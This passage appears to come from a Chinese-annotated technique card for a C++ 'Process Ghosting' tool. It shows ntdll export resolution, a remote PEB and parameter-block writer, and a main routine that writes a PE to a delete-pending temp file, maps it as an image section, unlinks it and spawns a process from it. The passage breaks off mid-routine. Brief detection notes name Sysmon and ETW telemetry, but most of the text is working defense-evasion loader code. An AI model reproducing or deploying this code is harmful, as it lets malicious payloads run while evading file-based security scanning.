            size_t len = wcslen(e) + 1;  // 含结尾 NUL 的字节/字符长度
            out.insert(out.end(), e, e + len);  // 整条环境变量追加到输出
        }
        e += wcslen(e) + 1;  // 前移到下一条环境变量
    }
    out.push_back(L'\0'); // 双 NUL 结束  // 双 NUL 结束整个环境块
    FreeEnvironmentStringsW((LPWCH)src);  // 释放系统分配的环境块副本
    return out;  // 返回过滤后的环境块
}
// 调用方以 1 MiB 为上限，避免异常环境块导致过大的跨进程写入。
// measureEnvBlock：在 capBytes 上限内测量双 NUL 结尾环境块的字节数。输入指针与容量，返回字节数；
// 找不到完整双 NUL 或超出上限返回 0，调用方据此按 E_VERIFY 拒绝环境块。
size_t measureEnvBlock(const wchar_t* p, size_t capBytes) {
    if (!p) return 0;  // 空指针表示无环境块
    size_t bytes = 0;  // 按字节累计，步进 sizeof(wchar_t)
    while (bytes + sizeof(wchar_t) * 2 <= capBytes) {  // 限制在上限内查找双 NUL
        if (!p[bytes / sizeof(wchar_t)] && !p[bytes / sizeof(wchar_t) + 1]) return bytes + sizeof(wchar_t) * 2;  // 连续两个 NUL 表示环境块结束，返回含双 NUL 的总字节数（第二个 NUL 紧随其后）
        bytes += sizeof(wchar_t);  // 逐 wchar_t 前进
    }
    return 0;  // 超限或未找到双 NUL 返回 0
}
// 以下辅助只操作本地内存，不触碰子进程地址空间。
// makeUs：用宽字符串内容为 UNICODE_STRING 赋值（Length 为字节数，MaximumLength 多留一个 NUL）。
// 输入目标结构与源串，无返回值；Buffer 指向源串存储，调用方须保证源串在参数块创建期间有效。
void makeUs(UNICODE_STRING& us, const std::wstring& s) {
    us.Length = (USHORT)(s.size() * sizeof(wchar_t));  // Length 不含结尾 NUL，单位为字节
    us.MaximumLength = (USHORT)(us.Length + sizeof(wchar_t));  // MaximumLength 为 Length + 一个 NUL 字符
    us.Buffer = const_cast<PWSTR>(s.c_str());  // Buffer 指向源串存储，不复制
}
```
条件：见卡头前提；本段另需本进程环境块可由 `GetEnvironmentStringsW` 读取，且字符串不以 `CSKF_` 开头者为子进程所需环境。
检测/噪声：无独立行为，随主流程（构造并写入子进程参数块 setupParams）触发；读写本进程环境不产生文件、进程或网络事件。

### 7. ntdll 函数指针表、导出解析、错误分类与句柄守卫

本段定义 12 个 ntdll 导出原型组成的 `NtApi` 表，用 `bind`/`resolveNt` 从已加载的 `ntdll.dll` 运行时解析文件、节、进程、线程与参数相关导出，用 `classifyNt` 把 NTSTATUS 映射到退出码 2/3/4 与 D02 错误短码，并用 RAII `HandleGuard` 在作用域结束时按约定 `NtClose` 句柄。输入为 `NtApi` 与 NTSTATUS，输出解析结果、分类后的 `rc`/`err` 与自动关闭；任一导出为空时 `resolveNt` 返回 `false`，由 `runGhost` 退出 2（`E_INTERNAL`）。

```cpp
// ProcessGhosting.cpp 第 7/10 段：ntdll 函数指针表、导出解析、错误分类与句柄守卫
// ---- ntdll 函数指针表 ----
// NtApi：12 个 ntdll 导出原型，覆盖文件创建/写入/删除挂起/建节/关闭、进程与线程创建、
// PEB 查询与跨进程读写、归一化参数块创建与销毁；任一指针为空即视为解析失败。
struct NtApi {
    NTSTATUS (NTAPI *CreateFile)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, MY_IO_STATUS_BLOCK*,
        MY_LARGE_INTEGER*, ULONG, ULONG, ULONG, ULONG, PVOID, ULONG);  // NtCreateFile：创建临时文件
    NTSTATUS (NTAPI *WriteFile)(HANDLE, HANDLE, PVOID, PVOID, MY_IO_STATUS_BLOCK*, PVOID, ULONG, MY_LARGE_INTEGER*, PULONG);  // NtWriteFile：按 ByteOffset 写入 PE
    NTSTATUS (NTAPI *SetInformationFile)(HANDLE, MY_IO_STATUS_BLOCK*, PVOID, ULONG, int);  // NtSetInformationFile：置/撤销删除挂起
    NTSTATUS (NTAPI *CreateSection)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, MY_LARGE_INTEGER*, ULONG, ULONG, HANDLE);  // NtCreateSection：由删除挂起文件建 SEC_IMAGE 节
    NTSTATUS (NTAPI *Close)(HANDLE);  // NtClose：关闭文件/节/进程/线程句柄
    NTSTATUS (NTAPI *CreateProcessEx)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, HANDLE, ULONG, HANDLE, HANDLE, HANDLE, BOOLEAN);  // NtCreateProcessEx：由节创建进程对象
    NTSTATUS (NTAPI *QueryInformationProcess)(HANDLE, int, PVOID, ULONG, PULONG);  // NtQueryInformationProcess：查询 PBI 取 PebBaseAddress
    NTSTATUS (NTAPI *ReadVirtualMemory)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);  // NtReadVirtualMemory：读取 PEB/ImageBaseAddress
    NTSTATUS (NTAPI *WriteVirtualMemory)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);  // NtWriteVirtualMemory：写远程参数块与 PEB.ProcessParameters
    NTSTATUS (NTAPI *CreateThreadEx)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, HANDLE, PVOID, PVOID, ULONG, ULONG_PTR, SIZE_T, SIZE_T, PVOID);  // NtCreateThreadEx：创建唯一初始线程
    NTSTATUS (NTAPI *CreateProcessParametersEx)(MY_RTL_USER_PROCESS_PARAMETERS**, PUNICODE_STRING, PUNICODE_STRING,  // RtlCreateProcessParametersEx：生成归一化参数块
        PUNICODE_STRING, PUNICODE_STRING, PVOID, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, ULONG);  // RtlDestroyProcessParameters：失败时释放本地参数块
    NTSTATUS (NTAPI *DestroyProcessParameters)(PVOID);
};
// bind：按名字从模块 m 解析一个导出并写入函数指针 fn。输入引用、模块句柄与导出名，
// 返回 true 表示地址非空；避免为每个导出重复写 reinterpret_cast。
template <typename T> bool bind(T& fn, HMODULE m, const char* name) {
    fn = reinterpret_cast<T>(GetProcAddress(m, name));  // 运行时取导出地址并隐式转换为目标函数指针类型
    return fn != nullptr;  // 空指针表示该导出不可用
}
// resolveNt：从已加载的 ntdll.dll 解析全部 12 个导出填入 a。输入/输出 NtApi，返回 bool；
// 模块缺失或任一导出为空立即短路返回 false，由 runGhost 记 api.resolved 并退出 2（E_INTERNAL）。
bool resolveNt(NtApi& a) {
    HMODULE m = GetModuleHandleW(L"ntdll.dll");  // ntdll 由系统加载到每个进程，无需释放模块句柄
    if (!m) return false;  // 取不到模块即无法解析任何导出
    return bind(a.CreateFile, m, "NtCreateFile") && bind(a.WriteFile, m, "NtWriteFile") &&  // 短路链：任一导出解析为空即整体失败
           bind(a.SetInformationFile, m, "NtSetInformationFile") && bind(a.CreateSection, m, "NtCreateSection") &&  // 节创建与删除挂起相关导出
           bind(a.Close, m, "NtClose") && bind(a.CreateProcessEx, m, "NtCreateProcessEx") &&  // 关闭与进程创建导出
           bind(a.QueryInformationProcess, m, "NtQueryInformationProcess") &&  // PEB 查询与内存读写导出
           bind(a.ReadVirtualMemory, m, "NtReadVirtualMemory") && bind(a.WriteVirtualMemory, m, "NtWriteVirtualMemory") &&  // 跨进程读/写导出
           bind(a.CreateThreadEx, m, "NtCreateThreadEx") &&  // 初始线程创建导出
           bind(a.CreateProcessParametersEx, m, "RtlCreateProcessParametersEx") &&  // 归一化参数块创建导出
           bind(a.DestroyProcessParameters, m, "RtlDestroyProcessParameters");  // 参数块销毁导出
}
// classifyNt：把失败的 NTSTATUS 映射为 D02 退出码与错误短码。输入 st，输出 rc 与 err；
// 拒绝访问/共享冲突归 4（E_PERM），删除挂起相关、映像格式/位数不符、参数/长度不符归 3（E_VERIFY），
// 其余原生调用失败归 2（E_INTERNAL），不打印 PE 内容或凭据。
void classifyNt(NTSTATUS st, int& rc, const char*& err) {
    if (st == STATUS_ACCESS_DENIED || st == STATUS_SHARING_VIOLATION) { rc = 4; err = "E_PERM: access denied"; }  // STATUS_ACCESS_DENIED / STATUS_SHARING_VIOLATION 归 E_PERM(4)
    else if (st == STATUS_DELETE_PENDING) { rc = 3; err = "E_VERIFY: STATUS_DELETE_PENDING"; }  // 删除挂起期间按路径打开归 E_VERIFY(3)
    else if (st == STATUS_CANNOT_DELETE) { rc = 3; err = "E_VERIFY: STATUS_CANNOT_DELETE"; }  // 映射后仍尝试置删除挂起归 E_VERIFY(3)
    else if (st == STATUS_FILE_DELETED) { rc = 3; err = "E_VERIFY: STATUS_FILE_DELETED"; }  // 句柄关闭后按路径打开归 E_VERIFY(3)
    else if (st == STATUS_IMAGE_MACHINE_TYPE_MISMATCH) { rc = 3; err = "E_VERIFY: image machine mismatch"; }  // 映像位数不匹配归 E_VERIFY(3)
    else if (st == STATUS_INVALID_IMAGE_FORMAT) { rc = 3; err = "E_VERIFY: invalid image format"; }  // 非有效 PE 映像归 E_VERIFY(3)
    else if (st == STATUS_INVALID_PARAMETER || st == STATUS_INFO_LENGTH_MISMATCH) { rc = 3; err = "E_VERIFY: invalid parameter"; }  // 参数或长度不符归 E_VERIFY(3)
    else { rc = 2; err = "E_INTERNAL: native call failed"; }  // 其余原生调用失败归 E_INTERNAL(2)
}
// HandleGuard：RAII 句柄守卫，持有 HANDLE 与对应 NtClose 函数指针；
// set 绑定新句柄与关闭函数，release 交出所有权，析构时自动调用 closeFn 关闭有效句柄。
struct HandleGuard {
    HANDLE h = nullptr;  // 当前托管的句柄
    NTSTATUS (NTAPI *closeFn)(HANDLE) = nullptr;  // 与该句柄匹配的 NtClose 指针
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE && closeFn) closeFn(h); }  // 析构时仅关闭有效且非 INVALID_HANDLE_VALUE 的句柄
    void set(HANDLE nh, NTSTATUS (NTAPI *fn)(HANDLE)) { h = nh; closeFn = fn; }  // 绑定新句柄与关闭函数（接管所有权）
    HANDLE release() { HANDLE t = h; h = nullptr; return t; }  // 交出所有权，避免析构重复关闭
};
```
条件：见卡头前提；本段另需系统已加载 `ntdll.dll`（Windows 默认状态），且目标 NTFS 卷支持删除挂起语义。
检测/噪声：`GetModuleHandleW`/`GetProcAddress` 解析 ntdll 导出属常见进程加载行为，不单独对应注入；句柄关闭随主流程触发。

### 8. 构造并写入子进程参数块

`setupParams` 通过查询并读取本地 PEB 取得归一化参数块，从 `PEB+0xC0` 提取桌面信息、用已过滤 `CSKF_*` 的环境块调用 `RtlCreateProcessParametersEx` 生成本地参数块，再将其与环境块按**与本地完全相同的虚拟地址**复制到子进程，最后把远程参数块地址写入子进程 `PEB.ProcessParameters`。输入为 `NtApi`、子进程句柄、子进程 PEB 地址与规范化载荷路径，输出为布尔结果和 `err`；本地 PEB 查询/读取失败、参数块过大、原地址 `VirtualAllocEx` 失败或任一短写均返回 `false` 并清理本地参数，由 `runGhost` 终止自建子进程并退出 2（或按 NTSTATUS 分类）。

```cpp
// ProcessGhosting.cpp 第 8/10 段：构造并写入子进程参数块
// setupParams：在子进程中构造并写入 RTL_USER_PROCESS_PARAMETERS 与环境块。
// 输入 api、子进程句柄 hProcess、子进程 PEB 地址 remotePeb 与规范化载荷路径 payloadFull，
// 输出 err；返回 true 表示参数已就绪。先查询/读取本地 PEB 取桌面信息与归一化参数块，
// 再调用 RtlCreateProcessParametersEx 生成本地参数块，按原地址复制到子进程并更新其 PEB.ProcessParameters。
// 失败分支：本地 PEB 查询/读取失败、参数块超 4 MiB、环境块非法、原地址分配失败或任一短写均返回 false，
// 并由 ParamGuard 释放本地参数块；调用方 runGhost 随后终止自建子进程并退出 2（或按 NTSTATUS 分类）。
// 构造并写入子进程参数块：归一化块与环境块必须留在原地地址
bool setupParams(const NtApi& api, HANDLE hProcess, PVOID remotePeb,
                 const std::wstring& payloadFull, std::string& err) {
    MY_PROCESS_BASIC_INFORMATION lpbi = {}; ULONG ret = 0;  // PBI 与返回长度
    NTSTATUS st = api.QueryInformationProcess(GetCurrentProcess(), 0, &lpbi, sizeof(lpbi), &ret);  // 查询本进程 ProcessBasicInformation(0) 取本地 PEB 地址
    if (!NT_SUCCESS(st) || !lpbi.PebBaseAddress) { err = "E_INTERNAL: local PEB query failed"; return false; }  // 查询失败或 PEB 为空则无法构造参数块
    MY_PEB myPeb = {}; SIZE_T rd = 0;  // 只读取 MY_PEB 前 0x28 字节，rd 接收实读长度
    st = api.ReadVirtualMemory(GetCurrentProcess(), lpbi.PebBaseAddress, &myPeb, sizeof(myPeb), &rd);  // 从本地 PEB 读 ProcessParameters 等字段
    if (!NT_SUCCESS(st) || rd != sizeof(myPeb)) { err = "E_INTERNAL: local PEB read failed"; return false; }  // 读取不足或失败即返回 E_INTERNAL
    std::wstring dir, sysDir, cmd = L"\"" + payloadFull + L"\"";  // 命令行用双引号包裹规范化载荷路径
    wchar_t dbuf[MAX_PATH], sbuf[MAX_PATH];  // 当前目录与系统目录缓冲
    DWORD dn = GetCurrentDirectoryW(MAX_PATH, dbuf); dir.assign(dbuf, dn);  // 取当前目录作为 CurrentDirectory.DosPath
    DWORD sn = GetSystemDirectoryW(sbuf, MAX_PATH); sysDir.assign(sbuf, sn);  // 取 System32 作为默认 DLL 搜索路径
    UNICODE_STRING uImg, uDll, uCur, uCmd, uTitle, uDesk = {}, uEmpty = {};  // 桌面/标题/空串 UNICODE_STRING，先零初始化
    makeUs(uImg, payloadFull); makeUs(uDll, sysDir); makeUs(uCur, dir); makeUs(uCmd, cmd);  // 映像路径、DLL 路径、当前目录、命令行均指向本地有效宽串
    uTitle.Length = uTitle.MaximumLength = uEmpty.Length = uEmpty.MaximumLength = 0;  // 标题与空串的字节长度与最大长度置 0
    uTitle.Buffer = uEmpty.Buffer = nullptr;  // 标题与空串缓冲区置空
    // 从本进程 PEB+0xC0 取 DesktopInfo（x64 RTL_USER_PROCESS_PARAMETERS 布局），可缺省
    const MY_RTL_USER_PROCESS_PARAMETERS* lp = (const MY_RTL_USER_PROCESS_PARAMETERS*)myPeb.ProcessParameters;  // 从本地 PEB.ProcessParameters 取桌面信息
    PUNICODE_STRING desktopInfo = nullptr;  // 缺省为 nullptr，允许参数块创建时不带桌面信息
    if (lp && lp->Length >= 0xD0) {  // 仅当本地参数块长度 >=0xD0 时才读取 +0xC0 字段
        const UNICODE_STRING* d = (const UNICODE_STRING*)((const BYTE*)lp + 0xC0);  // x64 RTL_USER_PROCESS_PARAMETERS 中 DesktopInfo 位于 +0xC0
        if (d->Length && d->Buffer) { uDesk = *d; desktopInfo = &uDesk; }  // 非空桌面信息才传给 RtlCreateProcessParametersEx
    }
    std::vector<wchar_t> env = buildCleanEnvironment(); // 已过滤 CSKF_*  // 已过滤 CSKF_* 的双 NUL 环境块
    MY_RTL_USER_PROCESS_PARAMETERS* params = nullptr;  // 接收本地归一化参数块指针
    st = api.CreateProcessParametersEx(&params, &uImg, &uDll, &uCur, &uCmd,  // 创建归一化参数块；环境块作为独立指针传入
        env.data(), &uTitle, desktopInfo, nullptr, nullptr, RTL_USER_PROC_PARAMS_NORMALIZED);  // 第三个参数为 ImagePathName，第四个为 DllPath，第五个为 CurrentDirectory
    if (!NT_SUCCESS(st) || !params || params->Length == 0 || params->Length > (4u << 20)) {  // 校验返回状态、指针非空与 Length 在 (0, 4 MiB] 内
        if (params) api.DestroyProcessParameters(params);  // 失败时销毁可能已分配的参数块
        err = "E_INTERNAL: RtlCreateProcessParametersEx failed"; return false;  // 参数块创建失败归 E_INTERNAL
    }
// ParamGuard：局部 RAII 守卫，在 setupParams 提前返回时调用 RtlDestroyProcessParameters 释放本地参数块。
    struct ParamGuard { NTSTATUS (NTAPI *fn)(PVOID); PVOID p; ~ParamGuard() { if (p && fn) fn(p); } } pg{ api.DestroyProcessParameters, params };  // 局部守卫：任何提前 return 都释放本地参数块
    // 归一化参数块内字符串/环境可能是相对基址的偏移，也可能是绝对指针；两种都兼容。
    uintptr_t envAddr = 0; size_t envBytes = 0;  // 记录环境块本地地址与字节数，供独立复制分支使用
    if (params->Environment) {  // 归一化块内 Environment 可能是偏移或绝对地址
        uintptr_t raw = (uintptr_t)params->Environment;  // 先按原始指针值读取
        envAddr = (raw < params->Length) ? (uintptr_t)params + raw : raw;  // 小于 params->Length 视为相对块基址偏移，否则视为绝对地址
        envBytes = measureEnvBlock((const wchar_t*)envAddr, 1u << 20);  // 在 1 MiB 上限内测量双 NUL 环境块长度
        if (envBytes == 0) { err = "E_VERIFY: environment block invalid"; return false; }  // 无法确认完整环境块则按 E_VERIFY 拒绝
    }
    // 必须在与原地址完全相同的地址分配：换地址会使归一化偏移全部失效。
    PVOID remoteParams = VirtualAllocEx(hProcess, params, params->Length, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);  // 必须在与原地址完全相同的地址分配：换地址会使归一化偏移全部失效
    if (remoteParams != (PVOID)params) { err = "E_INTERNAL: cannot reserve params at original address"; return false; }  // 无法在原地址预留则失败，不退化为换地址重试
    SIZE_T wr = 0;  // NtWriteVirtualMemory 的实写字节数
    st = api.WriteVirtualMemory(hProcess, params, params, params->Length, &wr);  // 源与目标同为本地参数块地址，按 Length 字节写入子进程
    if (!NT_SUCCESS(st) || wr != params->Length) { err = "E_INTERNAL: params write short"; return false; }  // 失败或短写归 E_INTERNAL，不继续写 PEB
    bool envInside = envAddr && envBytes && envAddr >= (uintptr_t)params && envAddr + envBytes <= (uintptr_t)params + params->Length;  // 判断环境块是否落在参数块范围内（无需单独复制）
    if (envAddr && !envInside) {  // 环境块在参数块之外时按原地址单独分配并写入
        PVOID remoteEnv = VirtualAllocEx(hProcess, (LPVOID)envAddr, envBytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);  // 同样要求原地分配，保持归一化指针有效
        if (remoteEnv != (LPVOID)envAddr) { err = "E_INTERNAL: cannot reserve env at original address"; return false; }  // 环境块原地址分配失败归 E_INTERNAL
        st = api.WriteVirtualMemory(hProcess, (PVOID)envAddr, (PVOID)envAddr, envBytes, &wr);  // 按原地址与环境块长度写入子进程
        if (!NT_SUCCESS(st) || wr != envBytes) { err = "E_INTERNAL: env write short"; return false; }  // 环境块写入失败或短写归 E_INTERNAL
    }
    // 写入目标必须是子进程 PEB 的远程地址 + ProcessParameters 偏移（不是本地副本字段）。
    PVOID paramPtr = (PVOID)params;  // 写入子进程 PEB 的远程地址必须是 pbi.PebBaseAddress + ProcessParameters 偏移
    st = api.WriteVirtualMemory(hProcess, (BYTE*)remotePeb + offsetof(MY_PEB, ProcessParameters),  // 目标地址为子进程 PEB+0x20，而非本地 PEB 副本字段
        &paramPtr, sizeof(paramPtr), &wr);  // 写入远程参数块指针（8 字节）
    if (!NT_SUCCESS(st) || wr != sizeof(paramPtr)) { err = "E_INTERNAL: PEB.ProcessParameters write failed"; return false; }  // 写入失败或短写归 E_INTERNAL，随后由 runGhost 终止子进程
    return true;  // 参数块与环境块均已就位，返回成功
}
```
条件：见卡头前提；本段另需子进程已由 `NtCreateProcessEx` 创建但尚未创建初始线程，且本地进程参数块中可选取桌面信息（缺省可为空）。
检测/噪声：对子进程 `PEB` 与参数块的 `NtWriteVirtualMemory` 可能对应 Sysmon 10（ProcessAccess）与 ETW-TI 遥测；参数块按原地址分配失败不得改为换地址重写，否则归一化偏移全部失效。

### 9. 主流程：删除挂起、建节、造进程与等待退出

`runGhost` 串起完整调用链：解析 ntdll 导出 → 在临时目录以 `DELETE` 权限创建唯一文件并分块写入 PE → 以 `FileDispositionInformation` 或 `FileDispositionInformationEx` 置删除挂起 → 由仍打开的文件句柄建 `SEC_IMAGE` 节并关闭文件句柄完成取消链接 → `NtCreateProcessEx(Section)` 造进程 → 读子进程 PEB 计算入口并调用 `setupParams` → `NtCreateThreadEx` 起初始线程 → 等待并核对退出码。输入为 `Config`、已校验 PE 字节、元数据与规范化路径，返回 0–4；建节失败撤销挂起并删临时文件，进程创建后失败或等待超时均 `TerminateProcess` 自建子进程，`HandleGuard` 按逆序关闭线程、进程与节句柄。

```cpp
// ProcessGhosting.cpp 第 9/10 段：主流程：删除挂起、建节、造进程与等待退出
// runGhost：Process Ghosting 主流程。输入已合并的 Config、已校验的 PE 字节与元数据、规范化路径 payloadFull，
// 返回 0（测试进程正常退出）或 1/2/3/4（按 D02 与 classifyNt 归类）；失败清理：建节前删临时文件，建节失败撤销
// 挂起并删文件，进程创建后失败或超时终止自建子进程，HandleGuard 按 hThread/hProcess/hSection 逆序关闭。
// 链路：解析 ntdll 导出 -> 临时目录建带 DELETE 权限文件并写入 PE -> 置删除挂起 -> 建 SEC_IMAGE 节
// -> 关文件句柄完成删除 -> NtCreateProcessEx(Section) -> 读子进程 PEB 算入口并写参数 -> NtCreateThreadEx -> 等待退出。
int runGhost(const Config& cfg, const std::vector<uint8_t>& payload, const PeInfo& pe, const std::wstring& payloadFull) {
    NtApi api = {};  // 清空 12 个导出指针，避免未解析时误用
    if (!resolveNt(api)) { LOG(ERROR, "api.resolved", 2, "ntdll export resolution failed", "E_INTERNAL"); return 2; }  // 解析失败记 api.resolved(ERROR) 并退出 2，尚未创建任何文件或进程
    LOG(INFO, "api.resolved", 0, "ntdll exports resolved");  // 导出就绪后记 api.resolved(INFO)
    // 1) 在用户临时目录创建唯一文件；NT 路径 \??\ 前缀对应 Win32 DOS 设备路径。
    wchar_t tdir[MAX_PATH]; DWORD tn = GetTempPathW(MAX_PATH, tdir);  // GetTempPathW 取系统临时目录（MAX_PATH 缓冲）
    if (tn == 0 || tn >= MAX_PATH) { LOG(ERROR, "file.created", 1, "GetTempPathW failed", "E_ARG"); return 1; }  // 获取失败或长度越界归 E_ARG(1)
    std::wstring tempFull; bool created = false;  // 记录最终临时绝对路径与是否找到可用文件名
    for (int seq = 0; seq < 32; ++seq) {  // 最多尝试 32 个序号，避免与既有文件冲突
        wchar_t name[128];  // 文件名缓冲：含 PID、TickCount64 与序号
        std::swprintf(name, 128, L"cskf-ghost-%lu-%llu-%d.tmp", GetCurrentProcessId(),  // cskf-ghost-<pid>-<tick>-<seq>.tmp 便于事后按模式核对清理
            (unsigned long long)GetTickCount64(), seq);  // GetTickCount64 提供毫秒级随机性
        tempFull = std::wstring(tdir, tn) + name;  // 拼接临时目录与候选文件名
        if (GetFileAttributesW(tempFull.c_str()) == INVALID_FILE_ATTRIBUTES) { created = true; break; }  // 文件不存在才选用该候选路径
    }  // 递增序号重试
    if (!created || tempFull.size() > 260) { LOG(ERROR, "file.created", 1, "cannot pick unique temp path", "E_ARG"); return 1; }  // 32 次均冲突或路径超 260 字符归 E_ARG(1)
    std::wstring ntPath = L"\\??\\" + tempFull;  // NT 路径前缀 \??\ 指向 Win32 DOS 设备命名空间
    UNICODE_STRING us = {}; makeUs(us, ntPath);  // 构造 UNICODE_STRING，供 NtCreateFile 使用
    MY_OBJECT_ATTRIBUTES oa = {}; myInitObjAttr(oa, &us);  // 初始化 OBJECT_ATTRIBUTES（OBJ_CASE_INSENSITIVE）
    MY_IO_STATUS_BLOCK iosb = {};  // 零初始化 IO_STATUS_BLOCK，供创建/写入/置位复用
    HANDLE hFileRaw = nullptr;  // 初始文件句柄为空
    // DELETE 权限必需；FILE_SUPERSEDE 覆盖 GetTempFileName 风格的空文件；不共享 DELETE。
    NTSTATUS st = api.CreateFile(&hFileRaw, SYNCHRONIZE | GENERIC_READ | GENERIC_WRITE | DELETE,  // SYNCHRONIZE|GENERIC_READ|GENERIC_WRITE|DELETE：DELETE 为置删除挂起必需权限
        &oa, &iosb, nullptr, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ | FILE_SHARE_WRITE,  // FILE_SHARE_READ|WRITE 不共享 DELETE；FILE_SUPERSEDE 覆盖同名的空残留文件
        FILE_SUPERSEDE, FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE, nullptr, 0);  // FILE_SYNCHRONOUS_IO_NONALERT|FILE_NON_DIRECTORY_FILE 限定同步普通文件
    if (!NT_SUCCESS(st)) {  // NtCreateFile 失败按 NTSTATUS 分类退出
        int rc; const char* e; classifyNt(st, rc, e);  // 获取 rc 与短码
        LOG(ERROR, "file.created", rc, "NtCreateFile failed", e); return rc;  // 记录 file.created 失败事件并返回
    }  // 失败路径无有效文件句柄，直接返回
    HandleGuard hFile; hFile.set(hFileRaw, api.Close);  // 用 HandleGuard 接管句柄，保证所有提前返回都会 NtClose
    LOG(INFO, "file.created", 0, "temp file opened with DELETE access");  // 记录 file.created 成功事件（不输出完整临时路径）
    // 2) 通过仍打开的文件句柄写入完整 PE；ByteOffset 显式推进，核对短写。
    size_t off = 0;  // 记录已写入偏移
    while (off < payload.size()) {  // 分块写至 payload 全部落盘
        ULONG chunk = (ULONG)std::min<size_t>(payload.size() - off, 1u << 20);  // 每块最多 1 MiB，避免单次 NT 写请求过大
        MY_LARGE_INTEGER li = {}; li.QuadPart = (LONGLONG)off;  // 构造显式 ByteOffset（LONGLONG），避免依赖文件当前位置
        iosb = {};  // 每次写之前清零 IO_STATUS_BLOCK
        st = api.WriteFile(hFile.h, nullptr, nullptr, nullptr, &iosb,  // NtWriteFile：句柄与可选事件/APC 均为空，仅传缓冲、长度与偏移
            (PVOID)(payload.data() + off), chunk, &li, nullptr);  // 第六参数为写缓冲，第七为字节数，第八为偏移，第九为可选键
        if (!NT_SUCCESS(st) || iosb.Information != chunk) {  // 同时核对 NTSTATUS 与 iosb.Information（短写）
            int rc; const char* e = "E_VERIFY: short write";  // 默认短码为 E_VERIFY: short write
            if (!NT_SUCCESS(st)) classifyNt(st, rc, e); else rc = 3;  // NTSTATUS 失败时按 classifyNt 覆盖 rc 与短码；短写归 rc=3
            LOG(ERROR, "file.written", rc, "NtWriteFile failed", e);  // 记录 file.written 失败事件
            DeleteFileW(tempFull.c_str()); return rc;  // 置位前失败：DeleteFileW 删除临时文件，随后 HandleGuard 关闭句柄
        }  // 返回失败码
        off += chunk;  // 推进偏移到下一块
    }  // 循环结束
    LOG(INFO, "file.written", 0, "payload written to temp file", nullptr, (long long)payload.size());  // 记录 file.written 成功事件与写入字节数
    // 3) 置删除挂起。此刻 SEC_IMAGE 尚未建立，NtClose 后文件才会被取消链接。
    if (cfg.dispositionEx == 0) {  // classic 分支使用 FileDispositionInformation(13)
        MY_FILE_DISPOSITION_INFORMATION di = { TRUE };  // DeleteFile=TRUE 置删除挂起
        st = api.SetInformationFile(hFile.h, &iosb, &di, sizeof(di), FileDispositionInformation);  // 通过仍打开的句柄置删除挂起；此刻 SEC_IMAGE 尚未建立
    } else {  // ex 分支使用 FileDispositionInformationEx(64)
        MY_FILE_DISPOSITION_INFORMATION_EX di = { FILE_DISPOSITION_DELETE };  // 仅置 FILE_DISPOSITION_DELETE，避免 POSIX/ON_CLOSE 改变删除时机
        st = api.SetInformationFile(hFile.h, &iosb, &di, sizeof(di), FileDispositionInformationEx);  // 通过扩展信息类置删除挂起
    }  // 信息类分支结束
    if (!NT_SUCCESS(st)) {  // 置位失败按 NTSTATUS 分类（如 STATUS_CANNOT_DELETE 归 3）
        int rc; const char* e; classifyNt(st, rc, e);  // 获取 rc 与短码
        LOG(ERROR, "file.disposition", rc, "set delete-pending failed", e);  // 记录 file.disposition 失败事件
        DeleteFileW(tempFull.c_str()); return rc;  // 置位失败时删除临时文件并关闭句柄，不建节
    }  // 返回失败码
    LOG(INFO, "file.disposition", 0, cfg.dispositionEx ? "delete pending set via FileDispositionInformationEx"  // 记录 file.disposition 成功事件与所选信息类
                                                        : "delete pending set via FileDispositionInformation");  // 根据 --disposition 选择日志文案
    // 4) 从删除挂起文件建 SEC_IMAGE 节，然后关闭唯一文件句柄完成删除。
    HANDLE hSectionRaw = nullptr;  // 初始节句柄为空
    st = api.CreateSection(&hSectionRaw, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile.h);  // SECTION_ALL_ACCESS + PAGE_READONLY + SEC_IMAGE + hFile：按 PE 映像语义映射删除挂起文件
    if (!NT_SUCCESS(st)) {  // 建节失败需撤销删除挂起并清理临时文件
        int rc; const char* e; classifyNt(st, rc, e);  // 获取 rc 与短码
        MY_FILE_DISPOSITION_INFORMATION cancel = { FALSE }; // 失败则撤销删除挂起  // DeleteFile=FALSE 撤销删除挂起（仅经典信息类分支可用）
        api.SetInformationFile(hFile.h, &iosb, &cancel, sizeof(cancel), FileDispositionInformation);  // 撤销挂起后再按路径删除失败文件
        DeleteFileW(tempFull.c_str());  // 删除临时文件并关闭句柄
        LOG(ERROR, "section.created", rc, "NtCreateSection(SEC_IMAGE) failed", e); return rc;  // 记录 section.created 失败事件并返回
    }  // 建节失败路径结束
    HandleGuard hSection; hSection.set(hSectionRaw, api.Close);  // 用 HandleGuard 接管节句柄
    LOG(INFO, "section.created", 0, "SEC_IMAGE section created from delete-pending file");  // 记录 section.created 成功事件
    api.Close(hFile.release()); // 最后一个句柄关闭 → 卷上取消链接；日志不记录具体临时路径  // 关闭最后一个文件句柄 -> NTFS 完成取消链接；hSection 仍持有映像，日志不记临时路径
    LOG(INFO, "file.deleted", 0, "file handle closed; deletion completed");  // 记录 file.deleted 成功事件

    // 5) 由 Section 创建进程：不走 CreateProcessW/NtCreateUserProcess，无加载器初始化。
    HANDLE hProcessRaw = nullptr;  // 初始进程句柄为空
    st = api.CreateProcessEx(&hProcessRaw, PROCESS_ALL_ACCESS, nullptr, NtCurrentProcess(),  // 以 hSection 与 NtCurrentProcess() 创建进程；PS_INHERIT_HANDLES，InJob=FALSE
        PS_INHERIT_HANDLES, hSection.h, nullptr, nullptr, FALSE);  // 不走 CreateProcessW/NtCreateUserProcess，因此无加载器初始化与进程参数
    if (!NT_SUCCESS(st)) {  // 创建失败按 NTSTATUS 分类（如位数不符 STATUS_IMAGE_MACHINE_TYPE_MISMATCH 归 3）
        int rc; const char* e; classifyNt(st, rc, e);  // 获取 rc 与短码
